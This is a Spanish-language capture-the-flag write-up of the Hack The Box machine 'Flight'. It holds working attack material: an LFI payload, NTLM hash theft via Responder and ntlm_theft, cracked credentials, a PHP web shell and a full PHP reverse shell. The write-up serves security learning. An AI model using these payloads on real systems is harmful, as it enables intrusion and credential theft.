---
hidden: true
icon: microsoft
---

# Flight

{% embed url="https://app.hackthebox.com/machines/Flight" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## Reconnaissance&#x20;

espacio de trabajo creacion

{% code overflow="wrap" %}
```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.228.128
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2522).png" alt=""><figcaption></figcaption></figure>

scan nmap&#x20;

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.228.120 -oG allPorts
```
{% endcode %}

> 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49695,53905

<figure><img src="../../.gitbook/assets/image (2526).png" alt=""><figcaption></figcaption></figure>

scan version nmap&#x20;

{% code overflow="wrap" %}
```bash
nmap -sCV -Pn -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49695,53905 10.129.228.120 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2661).png" alt=""><figcaption></figcaption></figure>

vemos que el dominio es flight.htb

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120
```
{% endcode %}

lo añadimos al etc hosts

{% code overflow="wrap" %}
```bash
echo '10.129.228.120 flight.htb' >> /etc/hosts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2548).png" alt=""><figcaption></figcaption></figure>

vemos que en flight.htb no parece haber nada interesante&#x20;

<figure><img src="../../.gitbook/assets/image (2558).png" alt=""><figcaption></figcaption></figure>

vamos a hacer brute force de subdomains y nos encunetra school

{% code overflow="wrap" %}
```bash
gobuster vhost -u "flight.htb" -w `fzf-wordlists` --append-domain -t 50
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2550).png" alt=""><figcaption></figcaption></figure>

lo añadimos tambien&#x20;

{% code overflow="wrap" %}
```bash
echo '10.129.228.120 school.flight.htb flight.htb' >> /etc/hosts
```
{% endcode %}

y vemos que la pagina hay esto&#x20;

<figure><img src="../../.gitbook/assets/image (2567).png" alt=""><figcaption></figcaption></figure>

y vemos que hay un parametro view que apunta la pagina que queremos ver

{% code overflow="wrap" %}
```bash
index.php?view=about.html
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2614).png" alt=""><figcaption></figcaption></figure>

y vemos que poninedo el full path podemos leer cualquier arcgivo del sistema

```bash
index.php?view=c:/WINDOWS/system32/drivers/etc/hosts
```

<figure><img src="../../.gitbook/assets/image (2620).png" alt=""><figcaption></figcaption></figure>

vemos que podemos ver los logs de apache tambien

{% code overflow="wrap" %}
```bash
view=C:/xampp/apache/logs/error.log
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2621).png" alt=""><figcaption></figcaption></figure>

vamos a enviar un curl&#x20;

{% code overflow="wrap" %}
```bash
curl -A '<?php system($_GET["cmd"]); ?>' "http://school.flight.htb/thispagedoesnotexist"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2623).png" alt=""><figcaption></figcaption></figure>

pero no funciona

{% code overflow="wrap" %}
```bash
index.php?view=C:/xampp/apache/logs/access.log&cmd=whoami
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2628).png" alt=""><figcaption></figcaption></figure>

vamos a ponernos en escucha con el responder y vamos a apuntar an uestro servidor y poner una ruta que no existe&#x20;

{% code overflow="wrap" %}
```bash
responder -I tun0
```
{% endcode %}

y apuntamos a una ruta que no existe

{% code overflow="wrap" %}
```bash
index.php?view=//10.10.15.2/iwdijdidwijdw
```
{% endcode %}

y capturamos el hash

<figure><img src="../../.gitbook/assets/image (2631).png" alt=""><figcaption></figcaption></figure>

y vamos a creackearlo

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

* svc\_apache
* S@Ss!K@\*t13

<figure><img src="../../.gitbook/assets/image (2632).png" alt=""><figcaption></figcaption></figure>

perfecto vamos a enumerar usuarios

{% code overflow="wrap" %}
```bash
rpcclient -U 'svc_apache%S@Ss!K@*t13' 10.129.228.120 -c 'enumdomusers'  | grep -oP '\[.*?\]' | grep -v '0x' | tr -d '[]'
```
{% endcode %}

> Administrator\
> Guest\
> krbtgt\
> S.Moon\
> R.Cold\
> G.Lors\
> L.Kein\
> M.Gold\
> C.Bum\
> W.Walker\
> I.Francis\
> D.Truff\
> V.Stevens\
> svc\_apache\
> O.Possum

<figure><img src="../../.gitbook/assets/image (2634).png" alt=""><figcaption></figcaption></figure>

vamos a enum con smamp y hay todas estas carptetas

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.228.120 -u 'svc_apache' -p 'S@Ss!K@*t13'
```
{% endcode %}

* Web
* Users
* Shared

<figure><img src="../../.gitbook/assets/image (2637).png" alt=""><figcaption></figcaption></figure>

y nos descargamos todo

{% code overflow="wrap" %}
```bash
smbclient --user "svc_apache" --password 'S@Ss!K@*t13' "//10.129.228.120/Web" -c 'prompt OFF; recurse ON; mget *'

smbclient --user "svc_apache" --password 'S@Ss!K@*t13' "//10.129.228.120/Users" -c 'prompt OFF; recurse ON; mget *'

smbclient --user "svc_apache" --password 'S@Ss!K@*t13' "//10.129.228.120/Shared" -c 'prompt OFF; recurse ON; mget *'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2653).png" alt=""><figcaption></figcaption></figure>

pero no hay nada...

y de momentocon el usuario svc\_apache no tenemos mucho derecho

vamos a ver si alguno de los usuarios actualies usa esa misma contraseña

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120 -u users.txt -p 'S@Ss!K@*t13' --continue-on-succes
```
{% endcode %}

y vemos que el usuario S.Moon tambien la usa

<figure><img src="../../.gitbook/assets/image (2660).png" alt=""><figcaption></figcaption></figure>

una cosa ocurre con este usuario muy rara y es que con smb map me pone read only

{% code overflow="wrap" %}
```bash
smbmap -H flight.htb -u s.moon -p 'S@Ss!K@*t13'      
```
{% endcode %}

y con nxc me pone read and wirte en el folder share&#x20;

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120 -u s.moon -p 'S@Ss!K@*t13' --shares
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2703).png" alt=""><figcaption></figcaption></figure>

### Infecting the SMB share with malicious files

vamos a usar el tool&#x20;

{% embed url="https://github.com/Greenwolf/ntlm_theft" %}

vamos a generar los ficheris que apunten a mi responder&#x20;

{% code overflow="wrap" %}
```bash
python3 ntlm_theft.py -g all -s 10.10.15.2 -f test
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2711).png" alt=""><figcaption></figcaption></figure>

nos conectmoas por smb

{% code overflow="wrap" %}
```bash
smbclient --user 's.moon' --password 'S@Ss!K@*t13' "//10.129.228.120/Shared"
```
{% endcode %}

nos ponemos en escucha con el responder

{% code overflow="wrap" %}
```bash
responder -I tun0
```
{% endcode %}

nos vamos a conectar y vamos a uplaod ficheros de la caprta test&#x20;

{% code overflow="wrap" %}
```bash
mput * 

y
y
y
y
```
{% endcode %}

y algunos nos lo deja y otros no&#x20;

<figure><img src="../../.gitbook/assets/image (2714).png" alt=""><figcaption></figcaption></figure>

y recibimos un hash del usuario  c,bum

{% code overflow="wrap" %}
```
c.bum::flight.htb:1122334455667788:6AF00B5057024CB0853C8ED5842BBC31:0101000000000000007F3509B972DD012ABD7ABD557525FE00000000020008004A00320054004C0001001E00570049004E002D005100480039003100320034003400580042004C004B0004003400570049004E002D005100480039003100320034003400580042004C004B002E004A00320054004C002E004C004F00430041004C00030014004A00320054004C002E004C004F00430041004C00050014004A00320054004C002E004C004F00430041004C0007000800007F3509B972DD01060004000200000008003000300000000000000000000000003000004AEC1ACDDE424A0FCBDAE7D10C361FE659D644F3E0204DE1C86B804A9FFF624D0A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E00310030002E00310035002E0032000000000000000000
```
{% endcode %}

y crackeamos el hash

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash2
```
{% endcode %}

la password es : Tikkycoll\_431012284

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.120 -u c.bum -p 'Tikkycoll_431012284'
```
{% endcode %}

y vemos que podemos escirbir en web

{% code overflow="wrap" %}
```bash
smbmap -H flight.htb -u c.bum -p 'Tikkycoll_431012284'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2725).png" alt=""><figcaption></figcaption></figure>

vamos a subir un cmd..php

{% code overflow="wrap" %}
```bash
<?php if(isset($_REQUEST['cmd'])){ echo '<pre>'; $cmd = ($_REQUEST['cmd']); system($cmd); echo '</pre>'; die; }?>
```
{% endcode %}

nos conectamos y lo subimos

{% code overflow="wrap" %}
```bash
smbclient --user 'c.bum' --password 'Tikkycoll_431012284' "//10.129.228.120/web
cd flight.htb
put cmd.php
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2760).png" alt=""><figcaption></figcaption></figure>

y luego vamos a y tenemos rce

{% code overflow="wrap" %}
```bash
http://flight.htb/cmd.php?cmd=whoami
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2769).png" alt=""><figcaption></figcaption></figure>

vamos a subir una revershelll

{% code overflow="wrap" %}
```bash
<?php
// Copyright (c) 2020 Ivan Šincek
// v2.6
// Requires PHP v5.0.0 or greater.
// Works on Linux OS, macOS, and Windows OS.
// See the original script at https://github.com/pentestmonkey/php-reverse-shell.
class Shell {
    private $addr  = null;
    private $port  = null;
    private $os    = null;
    private $shell = null;
    private $descriptorspec = array(
        0 => array('pipe', 'r'), // shell can read from STDIN
        1 => array('pipe', 'w'), // shell can write to STDOUT
        2 => array('pipe', 'w')  // shell can write to STDERR
    );
    private $buffer = 1024;  // read/write buffer size
    private $clen   = 0;     // command length
    private $error  = false; // stream read/write error
    private $sdump  = true;  // script's dump
    public function __construct($addr, $port) {
        $this->addr = $addr;
        $this->port = $port;
    }
    private function detect() {
        $detected = true;
        $os = PHP_OS;
        if (stripos($os, 'LINUX') !== false || stripos($os, 'DARWIN') !== false) {
            $this->os    = 'LINUX';
            $this->shell = '/bin/sh';
        } else if (stripos($os, 'WINDOWS') !== false || stripos($os, 'WINNT') !== false || stripos($os, 'WIN32') !== false) {
            $this->os    = 'WINDOWS';
            $this->shell = 'cmd.exe';
        } else {
            $detected = false;
            echo "SYS_ERROR: Underlying operating system is not supported, script will now exit...\n";
        }
        return $detected;
    }
    private function daemonize() {
        $exit = false;
        if (!function_exists('pcntl_fork')) {
            echo "DAEMONIZE: pcntl_fork() does not exists, moving on...\n";
        } else if (($pid = @pcntl_fork()) < 0) {
            echo "DAEMONIZE: Cannot fork off the parent process, moving on...\n";
        } else if ($pid > 0) {
            $exit = true;
            echo "DAEMONIZE: Child process forked off successfully, parent process will now exit...\n";
            // once daemonized, you will actually no longer see the script's dump
        } else if (posix_setsid() < 0) {
            echo "DAEMONIZE: Forked off the parent process but cannot set a new SID, moving on as an orphan...\n";
        } else {
            echo "DAEMONIZE: Completed successfully!\n";
        }
        return $exit;
    }
    private function settings() {
        @error_reporting(0);
        @set_time_limit(0); // do not impose the script execution time limit
        @umask(0); // set the file/directory permissions - 666 for files and 777 for directories
    }
    private function dump($data) {
        if ($this->sdump) {
            $data = str_replace('<', '&lt;', $data);
            $data = str_replace('>', '&gt;', $data);
            echo $data;
        }
    }
    private function read($stream, $name, $buffer) {
        if (($data = @fread($stream, $buffer)) === false) { // suppress an error when reading from a closed blocking stream
            $this->error = true;                            // set the global error flag
            echo "STRM_ERROR: Cannot read from {$name}, script will now exit...\n";
        }
        return $data;
    }
    private function write($stream, $name, $data) {
        if (($bytes = @fwrite($stream, $data)) === false) { // suppress an error when writing to a closed blocking stream
            $this->error = true;                            // set the global error flag
            echo "STRM_ERROR: Cannot write to {$name}, script will now exit...\n";
        }
        return $bytes;
    }
    // read/write method for non-blocking streams
    private function rw($input, $output, $iname, $oname) {
        while (($data = $this->read($input, $iname, $this->buffer)) && $this->write($output, $oname, $data)) {
            if ($this->os === 'WINDOWS' && $oname === 'STDIN') { $this->clen += strlen($data); } // calculate the command length
            $this->dump($data); // script's dump
        }
    }
    // read/write method for blocking streams (e.g. for STDOUT and STDERR on Windows OS)
    // we must read the exact byte length from a stream and not a single byte more
    private function brw($input, $output, $iname, $oname) {
        $size = fstat($input)['size'];
        if ($this->os === 'WINDOWS' && $iname === 'STDOUT' && $this->clen) {
            // for some reason Windows OS pipes STDIN into STDOUT
            // we do not like that
            // so we need to discard the data from the stream
            while ($this->clen > 0 && ($bytes = $this->clen >= $this->buffer ? $this->buffer : $this->clen) && $this->read($input, $iname, $bytes)) {
                $this->clen -= $bytes;
                $size -= $bytes;
            }
        }
        while ($size > 0 && ($bytes = $size >= $this->buffer ? $this->buffer : $size) && ($data = $this->read($input, $iname, $bytes)) && $this->write($output, $oname, $data)) {
            $size -= $bytes;
            $this->dump($data); // script's dump
        }
    }
    public function run() {
        if ($this->detect() && !$this->daemonize()) {
            $this->settings();

            // ----- SOCKET BEGIN -----
            $socket = @fsockopen($this->addr, $this->port, $errno, $errstr, 30);
            if (!$socket) {
                echo "SOC_ERROR: {$errno}: {$errstr}\n";
            } else {
                stream_set_blocking($socket, false); // set the socket stream to non-blocking mode | returns 'true' on Windows OS

                // ----- SHELL BEGIN -----
                $process = @proc_open($this->shell, $this->descriptorspec, $pipes, null, null);
                if (!$process) {
                    echo "PROC_ERROR: Cannot start the shell\n";
                } else {
                    foreach ($pipes as $pipe) {
                        stream_set_blocking($pipe, false); // set the shell streams to non-blocking mode | returns 'false' on Windows OS
                    }

                    // ----- WORK BEGIN -----
                    $status = proc_get_status($process);
                    @fwrite($socket, "SOCKET: Shell has connected! PID: {$status['pid']}\n");
                    do {
                        $status = proc_get_status($process);
                        if (feof($socket)) { // check for end-of-file on SOCKET
                            echo "SOC_ERROR: Shell connection has been terminated\n"; break;
                        } else if (feof($pipes[1]) || !$status['running']) {                 // check for end-of-file on STDOUT or if process is still running
                            echo "PROC_ERROR: Shell process has been terminated\n";   break; // feof() does not work with blocking streams
                        }                                                                    // use proc_get_status() instead
                        $streams = array(
                            'read'   => array($socket, $pipes[1], $pipes[2]), // SOCKET | STDOUT | STDERR
                            'write'  => null,
                            'except' => null
                        );
                        $num_changed_streams = @stream_select($streams['read'], $streams['write'], $streams['except'], 0); // wait for stream changes | will not wait on Windows OS
                        if ($num_changed_streams === false) {
                            echo "STRM_ERROR: stream_select() failed\n"; break;
                        } else if ($num_changed_streams > 0) {
                            if ($this->os === 'LINUX') {
                                if (in_array($socket  , $streams['read'])) { $this->rw($socket  , $pipes[0], 'SOCKET', 'STDIN' ); } // read from SOCKET and write to STDIN
                                if (in_array($pipes[2], $streams['read'])) { $this->rw($pipes[2], $socket  , 'STDERR', 'SOCKET'); } // read from STDERR and write to SOCKET
                                if (in_array($pipes[1], $streams['read'])) { $this->rw($pipes[1], $socket  , 'STDOUT', 'SOCKET'); } // read from STDOUT and write to SOCKET
                            } else if ($this->os === 'WINDOWS') {
                                // order is important
                                if (in_array($socket, $streams['read'])/*------*/) { $this->rw ($socket  , $pipes[0], 'SOCKET', 'STDIN' ); } // read from SOCKET and write to STDIN
                                if (($fstat = fstat($pipes[2])) && $fstat['size']) { $this->brw($pipes[2], $socket  , 'STDERR', 'SOCKET'); } // read from STDERR and write to SOCKET
                                if (($fstat = fstat($pipes[1])) && $fstat['size']) { $this->brw($pipes[1], $socket  , 'STDOUT', 'SOCKET'); } // read from STDOUT and write to SOCKET
                            }
                        }
                    } while (!$this->error);
                    // ------ WORK END ------

                    foreach ($pipes as $pipe) {
                        fclose($pipe);
                    }
                    proc_close($process);
                }
                // ------ SHELL END ------

                fclose($socket);
            }
            // ------ SOCKET END ------

        }
    }
}
echo '<pre>';
// change the host address and/or port number as necessary
$sh = new Shell('127.0.0.1', 9000);
$sh->run();
unset($sh);
// garbage collector requires PHP v5.3.0 or greater
// @gc_collect_cycles();
echo '</pre>';
?>
```
{% endcode %}

nos ponemos en escuha puerto4444&#x20;

{% code overflow="wrap" %}
```bash
rlwrap -nvlp 4444
```
{% endcode %}

y conseugnmos acceso

<figure><img src="../../.gitbook/assets/image (2770).png" alt=""><figcaption></figcaption></figure>

